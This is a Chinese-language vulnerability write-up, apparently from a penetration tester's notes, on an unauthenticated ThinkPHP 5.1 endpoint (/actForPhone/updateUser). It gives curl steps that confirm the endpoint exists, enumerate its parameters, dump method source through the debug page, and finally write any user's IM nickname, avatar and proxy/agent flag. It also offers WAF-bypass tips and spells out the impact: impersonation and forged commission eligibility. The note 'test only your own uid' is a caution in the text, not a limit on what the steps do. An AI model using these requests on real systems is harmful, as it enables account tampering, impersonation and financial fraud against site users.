# ThinkPHP5.1 /actForPhone/updateUser 零鉴权用户档案写（uid 直控 → 跨用户 thirdId + is_proxy 直写 userType，签名外发第三方 IM）

## 前置条件 / 适用面
- 目标为 ThinkPHP 5.1 站点，暴露 `/actForPhone/<method>` 这类「手机端(H5)直连控制器」路由（同族常见 `Bank.php`、`Customer.php`，与资金/代理业务同一后端）。
- **无需任何 token / Cookie / 账号**：零凭证即抵达方法参数绑定层（P2 实测）。
- `app_debug=true` 时最爽：数组参数可直接把方法体源码打到页面上；关闭时仍可用「方法参数错误 / Array to string conversion」形状判断端点与形参名。
- 适用面：找出「控制器方法没挂 usearch()/userauth()、且形参里带 uid 之类跨用户标识」的写接口；本条是用户档案写 + 代理身份位（userType）两类敏感字段。

## 原理（源码级）
调试页回显的 `Customer.php:652-670`：
```
656 public function updateUser($uid,$pet_name,$head_img,$is_proxy){
658   $url = env('IMCHATHD').'/h5-chat-api/api/chat/user/updateUser';
659   $privatekey = env('PRIKEY');
660   $datas = [
661     'thirdId'   => 'md_'.$uid,
662     'nickName'  => $pet_name,
663     'headUrl'   => $head_img,
664     'userType'  => $is_proxy,
665     'requestId' => $this->create_uuid(),
666     'timeStamp' => time()*1000
667   ];
669   $signValue = $this->getSignValueIm($datas,$privatekey);
```
- 方法体内**没有 `usearch()` / `userauth()`**，也没有 `WHERE id=... AND uid=...` 之类的归属条件 → 零鉴权。
- `$uid` 由 `input()` 直取（客户端可控），拼进 `thirdId='md_'.$uid` → 可以把第三方 IM 侧的档案指向**任意用户**。
- `$is_proxy` 直写 `userType` → **代理身份位**可被客户端伪造（影响返水/佣金/下发资格判定）。
- `$pet_name` / `$head_img` 直写昵称与头像（可做钓鱼/冒充/社工前置）。
- 组装完 `$datas` 后用 `env('PRIKEY')` 调 `getSignValueIm()` 签名，再发往 `env('IMCHATHD').'/h5-chat-api/api/chat/user/updateUser'` —— **签名由服务端代劳**，攻击者不需要知道 PRIKEY。
- 为什么长期没人发现：前端 bundle 里**零引用**该路径；看起来"正确"的入口 `/api/Customer/updateUser` 反而被路由层拒死（`Url.php:94-96` 的 `hasDefinedRoute()` 直接抛 404 `非法请求`）。只有 `actForPhone` 这条老式直连路由能打到方法。

## 复现步骤（替换 HOST:PORT，全程 `--noproxy '*'` 直连，间隔 ≥2s）
```bash
H=HOST:PORT
UA="Mozilla/5.0"

# ① 零 token 探活：证明端点存在且没有身份前置门
curl -sk --noproxy '*' -A "$UA" "https://$H/actForPhone/updateUser" \
  -o s1.body -w '%{http_code} %{size_download}\n'
# 期望：500 / ~32KB，body 含 <h1>方法参数错误:uid</h1> 与 Container.php:480

# ② 参数按序绑定：加第一个参数后错误名推进到 pet_name
curl -sk --noproxy '*' -A "$UA" -X POST "https://$H/actForPhone/updateUser" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'uid[]=x' -o s2.body -w '%{http_code} %{size_download}\n'
# 期望：500，「方法参数错误:pet_name」⇒ 形参顺序为 (uid, pet_name, head_img, is_proxy)

# ③ 四参数组触发调试页，读方法体（关键一步）
curl -sk --noproxy '*' -A "$UA" -X POST "https://$H/actForPhone/updateUser" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'uid[]=x&pet_name[]=x&head_img[]=x&is_proxy[]=x&version=36&channel=h5' \
  -o s3.body -w '%{http_code} %{size_download}\n'
# 期望：500 / ~35KB，body 含
#   <h1>Array to string conversion</h1>  异常点 Customer.php:661
#   以及 652-670 行完整源码、Call Stack、绝对路径
# （原报文还带一个 source 类客户端参数，键名在记录时被平台类别词替换，非关键）

# ④ 路由对照：证明"看起来正确"的入口确实打不通
curl -sk --noproxy '*' -A "$UA" -X POST "https://$H/api/Customer/updateUser" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'token=x&pet_name[]=x' -o s4.body -w '%{http_code} %{size_download}\n'
# 期望：404 <h1>非法请求:api/Customer/updateUser</h1>，Url.php:95
```

## 判据
| 观测 | 含义 |
|---|---|
| 500 + `方法参数错误:uid` + `Container.php:480` | 端点真实、无身份前置门、形参名已知 |
| 500 + `方法参数错误:pet_name`（补了 uid 之后） | 形参按位置绑定，顺序确定 |
| 500 + `Array to string conversion` + 异常行落在 `'md_'.$uid` 拼接处 | 该参数确实进入字符串拼接 → uid 为跨用户标识 |
| 500 + 调试页回吐方法体且**不含** usearch()/userauth() | 鉴权缺失成立（源码级证据） |
| `POST /api/<Controller>/<method>` → 404 `非法请求` + `Url.php:9x` | 框架路由白名单机制，解释为何必须走 `/actForPhone/` |
| 200 + 正常业务 JSON | app_debug 已关或方法体内有前置校验，本路不通 |

## 实际写入与回读（授权前提下）
把数组换成标量即可真正落库 / 外发：
```bash
curl -sk --noproxy '*' -X POST "https://$H/actForPhone/updateUser" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'uid=<自己的测试uid>&pet_name=kbprobe&head_img=https://example.invalid/c.png&is_proxy=0'
```
验证要点：IM 侧档案回读 `thirdId='md_'+uid` 的 nickName/headUrl 是否变化；`is_proxy=1` 是否使账号的 userType 变代理。**只用自己的测试 uid 做灰度，改他人 uid 等于越权改档。**

## 失败时的常见原因
- **404 `非法请求`**：走了 `/api/Customer/...` 前缀。该方法只挂在 `/actForPhone/` 直连路由上，改回来。
- **500 但只给 `方法参数错误`，补参后 200**：方法体内有隐式身份门（如 `input('token')` 查库），或 app_debug 关导致拿不到源码；按 ② 的形状逐个推进形参名。
- **500 无源码、只有一行友好错误**：`APP_DEBUG=false` 或自定义异常模板；降级为「参数名 oracle」，别硬求源码。
- **`[]` 被 WAF 拦**：URL 编码 `%5B%5D`，或换 `uid[0]=x`。
- **`Array to string conversion` 出现在别的行**：说明数组打到了别的形参，核对形参顺序（uid→pet_name→head_img→is_proxy）。
- **200 且无任何变化**：可能命中了缓存/前置的 `if(!$uid) return` 分支，或该部署已补鉴权，止损。

## 边界（如实记录，别夸大）
- 661 行先抛 500，**669 行之后的 curl 外发与第三方返回都不在调试页里** → 「第三方 IM 是否接受这次写入」未端到端验证。
- 未用标量 uid 做真实写入（护栏），因此「档案真的被改」只有源码推演，没有回读证据；要闭环必须补一次自控 uid 的写入+回读。
- 报错少给一个形参就换错误名，说明是 TP5.1 的参数绑定（`Container.php:480`），不是业务自校验。

## 资金/权限链上的意义
`is_proxy → userType` 直接决定账号是不是代理、拿不拿得到返水与下发资格；`thirdId` 可指向任意 uid 意味着能覆盖他人 IM 档案做冒充与社工。作为「取得身份/权限」这一环的旁路原语，比爆破后台更安静，且不需要任何凭据。